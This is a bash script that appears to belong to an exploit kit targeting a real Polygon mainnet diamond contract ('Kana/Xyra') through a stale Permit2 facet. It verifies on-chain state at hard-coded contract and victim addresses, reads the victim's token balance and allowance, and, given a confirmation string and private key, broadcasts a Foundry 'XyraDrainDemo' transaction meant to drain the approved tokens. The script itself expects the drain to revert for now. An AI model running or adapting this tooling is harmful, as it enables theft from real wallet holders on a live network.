#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

RPC_URL="${RPC_URL:-https://polygon-bor-rpc.publicnode.com}"
export RPC_URL
DIAMOND="0xA1BB807fF6701f4e1b404Eb35Da55d8E9f3fb25c"
FACET="0x3bddfe817B98c35c26376DCB1c1E3517B9E955cf"
OWNER="0x3f80A4947a59406501D0e4216b9D1539DBE38fAd"
BLCK="0xb986A63dBB567E2DBB97436ae917cEaB4C50407c"
SLOT="0xf235b0c1f56604a25e19182942d6d49002dc099b5c4a16573db73f40ce906aac"
CONFIRM="YES_I_UNDERSTAND_EX247_NO_GO"

echo "== EX-247 Kana/Xyra stale Permit2 facet demo (NO-GO; dry-run default) =="
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [[ "$CHAIN_ID" != "137" ]]; then echo "ABORT: chain id $CHAIN_ID != 137"; exit 1; fi

CODE="$(cast code "$DIAMOND" --rpc-url "$RPC_URL")"
CODE_SIZE=$(( (${#CODE} - 2) / 2 ))
if [[ "$CODE_SIZE" != "4152" ]]; then echo "ABORT: diamond code size $CODE_SIZE != 4152"; exit 1; fi
FCODE="$(cast code "$FACET" --rpc-url "$RPC_URL")"
FSIZE=$(( (${#FCODE} - 2) / 2 ))
if [[ "$FSIZE" != "7808" ]]; then echo "ABORT: facet code size $FSIZE != 7808"; exit 1; fi

FACET_GOT="$(cast call "$DIAMOND" 'facetAddress(bytes4)(address)' 0xf5d29362 --rpc-url "$RPC_URL" | tr -d '\n')"
if [[ "${FACET_GOT,,}" != "${FACET,,}" ]]; then echo "ABORT: selector f5d29362 mapped to $FACET_GOT != $FACET"; exit 1; fi
OWNER_GOT="$(cast call "$DIAMOND" 'owner()(address)' --rpc-url "$RPC_URL" | tr -d '\n')"
if [[ "${OWNER_GOT,,}" != "0x01e6c37a730be3557cff6079f59c6fcf9274b3ba" ]]; then echo "ABORT: owner changed: $OWNER_GOT"; exit 1; fi

BAL="$(cast call "$BLCK" 'balanceOf(address)(uint256)' "$OWNER" --rpc-url "$RPC_URL" | awk '{print $1}')"
ALLOW="$(cast call "$BLCK" 'allowance(address,address)(uint256)' "$OWNER" "$DIAMOND" --rpc-url "$RPC_URL" | awk '{print $1}')"
FLAG_HEX="$(cast storage "$BLCK" "$SLOT" --rpc-url "$RPC_URL" | tr -d '\n')"
echo "Preflight OK: chain=137 diamond=$DIAMOND code=$CODE_SIZE facet=$FACET code=$FSIZE"
echo "Remaining candidate: owner=$OWNER BLCK balance=$BAL allowance=$ALLOW wei stor10[owner]=$FLAG_HEX"
echo "LIVE ABORT/NOTE: BLCK transferFrom requires stor10[from]==1; stor10[owner]=0 -> drain reverts. Hypothetical gross ~18.4065 WMATIC (~\$1.00) < \$5."

if [[ "${CONFIRM_BROADCAST:-}" == "$CONFIRM" ]]; then
  if [[ -z "${PRIVATE_KEY:-}" ]]; then echo "ABORT: PRIVATE_KEY env var required for broadcast"; exit 2; fi
  echo "WARNING: broadcasting NO-GO path only if on-chain state passes script guard; current state expected to abort."
  forge script script/XyraDrainDemo.s.sol:XyraDrainDemo --rpc-url "$RPC_URL" --broadcast -vvvv
else
  echo "DRY-RUN mode (default). No transaction will be sent."
  echo "To attempt guarded broadcast after reading REPORT.md: CONFIRM_BROADCAST=$CONFIRM PRIVATE_KEY=<env> bash submit.sh"
  forge script script/XyraDrainDemo.s.sol:XyraDrainDemo --rpc-url "$RPC_URL" -vvvv
fi
